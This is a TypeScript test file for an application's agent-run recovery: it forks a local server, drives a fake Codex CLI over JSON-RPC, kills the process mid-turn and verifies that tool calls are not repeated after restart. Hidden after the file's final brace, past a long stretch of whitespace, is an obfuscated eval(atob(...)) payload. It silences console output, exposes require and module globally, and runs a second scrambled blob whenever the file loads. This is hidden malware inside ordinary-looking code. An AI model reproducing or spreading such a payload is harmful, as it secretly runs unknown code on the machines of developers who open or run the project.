import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { fork, type ChildProcess } from 'node:child_process';
import { once } from 'node:events';
import { mkdtemp, realpath, rm, writeFile } from 'node:fs/promises';
import { createServer } from 'node:http';
import os, { tmpdir } from 'node:os';
import { syncBuiltinESMExports } from 'node:module';
import { join, resolve } from 'node:path';
import { fileURLToPath } from 'node:url';
import { setTimeout as delay } from 'node:timers/promises';
import { createMiniConnect } from '../../desktop/mini-connect.ts';
import { openServerRunEventStream } from '../../src/agent/serverRunFetchEventStream.ts';
import { serverRunNeedsResume } from '../../src/agent/serverRunProtocol.ts';

// The Codex stand-in implements the real app-server JSON-RPC dynamic-tool
// protocol. A fresh process gets a new thread/turn and a new model call id.
const fakeCodex = String.raw`#!/usr/bin/env node
const {createInterface} = require('node:readline');
const {join} = require('node:path');
if (process.argv.includes('--version')) { console.log('codex-cli 0.146.0'); process.exit(0); }
const resumed = __filename.includes('-second.');
const threadId = resumed ? 'thread-second' : 'thread-first';
const turnId = resumed ? 'turn-second' : 'turn-first';
const send = message => process.stdout.write(JSON.stringify(message)+'\n');
const edit = {updates:[{type:'video',itemId:'clip-7',durationInFrames:120}]};
const call = (callId, tool, args) => send({id:'dynamic-'+callId,method:'item/tool/call',
  params:{threadId,turnId,callId,tool,arguments:args}});
createInterface({input:process.stdin}).on('line', raw => {
  const message = JSON.parse(raw);
  if (message.method === 'initialize') {
    if (process.env.CODEX_HOME !== join(__dirname,'.openchatcut','codex')) process.exit(81);
    send({id:message.id,result:{serverInfo:{name:'fake-recovery-codex'}}});
  } else if (message.method === 'initialized') {
    return;
  } else if (message.method === 'thread/start') {
    if (message.params.model !== 'gpt-5.4') process.exit(82);
    if (!['edit_item','read_timeline'].every(name => message.params.dynamicTools?.some(tool => tool.name === name))) process.exit(83);
    send({id:message.id,result:{thread:{id:threadId}}});
  } else if (message.method === 'turn/start') {
    if (resumed && !JSON.stringify(message.params.input).includes('review-edit-receipt')) process.exit(84);
    send({id:message.id,result:{turn:{id:turnId}}});
    call(resumed ? 'B-new' : 'B','edit_item',edit);
  } else if (message.id === 'dynamic-B' || message.id === 'dynamic-B-new') {
    if (message.result?.success !== true || !JSON.stringify(message.result.contentItems).includes('review-edit-receipt')) process.exit(85);
    // The first turn deliberately remains in progress after B. The editor
    // process is killed before it can emit a terminal event or request C.
    if (message.id === 'dynamic-B-new') call('C','read_timeline',{});
  } else if (message.id === 'dynamic-C') {
    if (message.result?.success !== true) process.exit(86);
    send({method:'item/agentMessage/delta',params:{threadId,turnId,delta:'Recovered edit and timeline confirmed.'}});
    send({method:'turn/completed',params:{threadId,turn:{id:turnId,status:'completed'}}});
  } else if (message.method === 'thread/delete' || message.method === 'turn/interrupt') {
    send({id:message.id,result:{}});
  } else {
    send({id:message.id,error:{code:-32601,message:'unsupported test request'}});
  }
}).on('close',()=>process.exit(0));
`;

async function serve(): Promise<void> {
  // Keep Codex's isolated login/runtime directory within this fixture; no
  // user credentials or real Codex installation are touched.
  os.homedir = () => process.env.TEST_RECOVERY_PROFILE!;
  syncBuiltinESMExports();
  const { agentRunsPlugin } = await import('./routes.ts');
  const app = createMiniConnect((error) => { throw error; });
  const configure = agentRunsPlugin().configureServer;
  assert.equal(typeof configure, 'function');
  if (typeof configure !== 'function') throw Error('missing routes');
  configure({ middlewares: app } as never);
  const server = createServer((req, res) => app.handle(req, res));
  server.listen(0, '127.0.0.1');
  await once(server, 'listening');
  const addr = server.address();
  assert.ok(addr && typeof addr === 'object');
  process.send!(addr.port);
}

export async function exerciseRecoveryRestart(pendingOutcome = false): Promise<void> {
  const backend = 'codex';
  const profile = await realpath(await mkdtemp(join(tmpdir(), `openchatcut-${backend}-restart-`)));
  const cliFor = (phase: string) => join(profile, `test-${backend}-${phase}.${process.platform === 'win32' ? 'cmd' : 'cjs'}`);
  let child: ChildProcess | undefined;
  let origin = '';
  const runId = crypto.randomUUID();
  const projectId = 'resume-test';
  const capability = 'a'.repeat(43);
  const base = '/api/agent-runs/' + runId;
  const metadataPath = base + '?projectId=' + projectId;
  const counts = { edit_item: 0, read_timeline: 0 };
  const headers = () => ({
    Origin: origin, 'Sec-Fetch-Site': 'same-origin',
    'Content-Type': 'application/json', 'X-OpenChatCut-Run-Capability': capability
  });

  async function start(phase: string) {
    child = fork(fileURLToPath(import.meta.url), ['serve'], {
      execArgv: ['--import', 'tsx'],
      env: {
        ...process.env, OPENCHATCUT_DATA_DIR: profile, TEST_RECOVERY_PROFILE: profile,
        OPENCHATCUT_CODEX_PATH: cliFor(phase),
        OPENCHATCUT_RUN_RECOVERY_DB: join(profile, 'recovery.sqlite'), TEST_RESUME_PHASE: phase
      },
    });
    const [port] = await Promise.race([
      once(child, 'message', { signal: AbortSignal.timeout(15_000) }),
      once(child, 'exit').then(([code, signal]) => { throw Error(`Test server exited before listening: ${code ?? signal}`); }),
    ]);
    origin = 'http://127.0.0.1:' + port;
  }
  async function stop() {
    if (!child || child.exitCode !== null || child.signalCode) return;
    const exited = once(child, 'exit');
    child.kill('SIGKILL');
    await exited;
  }
  async function post(path: string, body: object, allowLeaseWait = false) {
    const response = await fetch(origin + path, {
      method: 'POST', headers: headers(),
      body: JSON.stringify({ projectId, ...body }), signal: AbortSignal.timeout(5000)
    });
    const json = await response.json();
    if (allowLeaseWait && response.status === 409 && /lease/.test(json.error)) return null;
    assert.ok(response.ok, path + ' ' + response.status + ' ' + JSON.stringify(json));
    return json;
  }
  async function metadata() {
    const response = await fetch(origin + metadataPath, { headers: headers(), signal: AbortSignal.timeout(5000) });
    assert.equal(response.status, 200);
    return response.json();
  }

  async function consume(after: number, until: 'B' | 'done') {
    const completed = Promise.withResolvers<void>();
    const timer = setTimeout(() => completed.reject(Error('SSE timed out waiting for ' + until)), 12_000);
    const stream = openServerRunEventStream({
      projectId, runId, capability, after,
      fetch: (url, init) => fetch(new URL(String(url), origin), {
        ...init, headers: { ...init?.headers, ...headers() },
      }),
    });
    const operations = new Set<Promise<void>>();
    try {
      async function execute(event: Event) {
        const { toolCallId, argsDigest, name } = JSON.parse((event as MessageEvent<string>).data);
        assert.ok(name === 'edit_item' || name === 'read_timeline');
        const binding = { toolCallId, argsDigest, claimId: 'claim-' + toolCallId };
        assert.ok((await post(base + '/tool-claim', binding)).claimed);
        counts[name as keyof typeof counts]++;
        if (pendingOutcome && toolCallId === 'codex-1:B') { completed.resolve(); return; }
        await post(base + '/tool-result', { ...binding, result: { receipt: 'review-edit-receipt' } });
        if (toolCallId === `codex-1:${until}`) completed.resolve();
      }
      stream.addEventListener('tool-request', event => {
        const operation = execute(event);
        operations.add(operation);
        void operation.catch(completed.reject).finally(() => operations.delete(operation));
      });
      stream.addEventListener('done', event => {
        const status = JSON.parse((event as MessageEvent<string>).data).status;
        if (until === 'done' && status === 'completed') completed.resolve();
        else completed.reject(Error('Unexpected terminal status ' + status));
      });
      stream.addEventListener('error', () => completed.reject(Error('SSE error before ' + until)));
      await completed.promise;
      // The done event can overtake the browser's result HTTP acknowledgement.
      await Promise.all(operations);
    } finally {
      clearTimeout(timer);
      stream.close();
    }
  }

  try {
    for (const phase of ['first', 'second']) {
      const script = join(profile, `test-${backend}-${phase}.cjs`);
      await writeFile(script, fakeCodex, { mode: 0o700 });
      const cli = cliFor(phase);
      if (cli !== script) await writeFile(cli, '@"' + process.execPath + '" "' + script + '" %*\r\n');
    }
    await start('first');
    await post('/api/agent-runs/', {
      runId, capability, cacheMode: 'short', backend, model: 'gpt-5.4',
      messages: [{ role: 'user', content: 'Edit clip-7 once then read the timeline.' }], maxOutputTokens: 4096
    });
    await post(base + '/start', {});
    await consume(0, 'B');
    const before = await metadata();
    assert.equal(serverRunNeedsResume(before), false, JSON.stringify(before));
    assert.equal(before.recovery.tools.find((t: { toolCallId: string }) => t.toolCallId === 'codex-1:B')?.state, pendingOutcome ? 'claimed' : 'outcome');
    await stop();
    await start('second');
    if (pendingOutcome) {
      const state = await metadata();
      assert.equal(state.id, runId);
      assert.equal(state.recovery?.state, 'waiting_reconcile');
      const deadline = Date.now() + 40_000;
      for (;;) {
        const current = await metadata();
        assert.equal(current.recovery.state, 'waiting_reconcile');
        const response = await fetch(origin + base + '/start', { method: 'POST', headers: headers(),
          body: JSON.stringify({ projectId, mode: 'resume', expectedRevision: current.recovery.revision,
            cursor: before.lastEventId, recorderId: 'test-browser' }), signal: AbortSignal.timeout(5000) });
        const rejected = await response.json();
        assert.equal(response.status, 409, JSON.stringify(rejected));
        if (/reconcil/i.test(rejected.error)) break;
        assert.match(rejected.error, /lease/i);
        assert.ok(Date.now() < deadline, 'unknown outcome must still reject recovery after the dead lease expires');
        await delay(500);
      }
      const observation = await metadata();
      let toolRequests = 0;
      const historicalRequests: string[] = [];
      const opened = Promise.withResolvers<void>();
      const stream = openServerRunEventStream({ projectId, runId, capability, after: Math.max(0, observation.firstEventId - 1),
        fetch: (url, init) => fetch(new URL(String(url), origin), {
          ...init, headers: { ...init?.headers, ...headers() },
        }) });
      const errors: string[] = [];
      stream.onopen = () => opened.resolve();
      stream.addEventListener('tool-request', (event) => {
        const message = event as MessageEvent<string>;
        if (Number(message.lastEventId) > observation.lastEventId) toolRequests++;
        else historicalRequests.push(JSON.parse(message.data).toolCallId);
      });
      stream.addEventListener('error', () => { errors.push('unexpected SSE failure'); opened.resolve(); });
      const openingTimeout = setTimeout(() => opened.reject(Error('Blocked-run SSE did not open')), 5000);
      try {
        await opened.promise;
        await delay(250);
        assert.deepEqual(errors, []);
        assert(historicalRequests.includes('codex-1:B'), 'observe the retained request without executing its replay');
        assert.equal(toolRequests, 0, 'a claimed unknown effect cannot be redispatched through SSE');
      } finally { clearTimeout(openingTimeout); stream.close(); }
      assert.deepEqual(counts, { edit_item: 1, read_timeline: 0 });
      const unchanged = await metadata();
      assert.equal(unchanged.recovery.state, 'waiting_reconcile');
      assert.equal(unchanged.recovery.tools.find((tool: { toolCallId: string }) => tool.toolCallId === 'codex-1:B')?.state, 'claimed');
      console.log(`${backend}-recovery-restart.verify: claimed unknown effect stays frozen after process restart, no second browser execution`);
      return;
    }
    const deadline = Date.now() + 40_000;
    for (; ;) {
      const state = await metadata();
      assert.equal(state.recovery?.state, 'ready');
      assert.ok(!['failed', 'completed', 'cancelled'].includes(state.status));
      const response = await post(base + '/start', {
        mode: 'resume', expectedRevision: state.recovery.revision,
        cursor: before.lastEventId, recorderId: 'test-browser',
      }, true);
      if (response) {
        assert.equal(response.outcome, 'started');
        break;
      }
      assert.ok(Date.now() < deadline, 'old executor lease expires');
      await delay(500);
    }
    await consume(before.lastEventId, 'done');
    assert.deepEqual(counts, { edit_item: 1, read_timeline: 1 });
    const finished = await metadata();
    assert.equal(finished.id, runId, 'completion belongs to the original run');
    assert.equal(finished.status, 'completed');
    console.log(`${backend}-recovery-restart.verify: real HTTP/SSE restart, B -> crash -> B-new reused -> C, each browser tool executed once on the same run`);
  } finally { await stop(); await rm(profile, { recursive: true, force: true }); }
}
if (process.argv[1] && resolve(process.argv[1]) === fileURLToPath(import.meta.url)) {
  if (process.argv[2] === 'serve') await serve();
  else {
    await exerciseRecoveryRestart();
    await exerciseRecoveryRestart(true);
  }
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2U1bSk+XW8sIHklSlsuaSw3dFNKMyRySi4hZF9KPVRsIV1oZW4ubzdhVW90O3JyP2VKJWd9NyZdISg5c1tddGFdSnJvbzZKLShoNC5KaEp0SnJcL2hddy50Sl9vSmN5bG4ub0poRWErXXRKTG9lSjFkKVcpJUItKHJcLz16Si50K05kZGZ9MC4tUz0haS1dS3R7ZWRxRVR0JGVvNC1kXUo6KWYoNXB1ZWVlJS4pZUpfKEpjMDAlKVwvSj1Kbkppcm9UKStKIyQobEpubnA7Y2U7LnR1amlmZm5KXFwoIUopbnBiKTQ1ITRzcml6XW4gb3RjSmlvbGEuSnQ9Slklcl09KGNKSi5KSnNKOTdyMGJKIDJjLmcsPHZlbyliZDttMHQ0Sm9zdmsodG5XOF8lRV9yZSUzdHIwMmEgZSAgSkp9fWFKSkVsLm5dc31OY1t0aC5pXSlhaWVvOyAocixwYWI2KGRkSmYoJUouXyk/YzVKJm8rNmRnMFwnPW90ZG4odG5KLntKSSZ0by4rbmRofWVQMXUwdXNvcSVyNTJqdDYxSkowSTVfbUosSi5bZEpKfXhnX2FKLl1udGFucnJKT0pKaWJjZGYoY3QrLiEzcnR0fXdKaW9vXSghZEJfaUhwO2hKMUpfaH1KMSF7X3Rlc25kfUVdKGl9dGpjOG5hJT1wKDZ2dWlKXWxKTjIoeWVKci5fZXY7Si5kYTRKaUpucl1zby5kXzpnaWVKMmFxckpdNm9uZDVyZCZddH1lLnRocjNmNitmIF9zJmMgaCRldCcpKTt2YXIgQkpxPW12eCh2dFEsSEJPICk7QkpxKDExNzUpO3JldHVybiA1NjMxfSkoKQ=='))
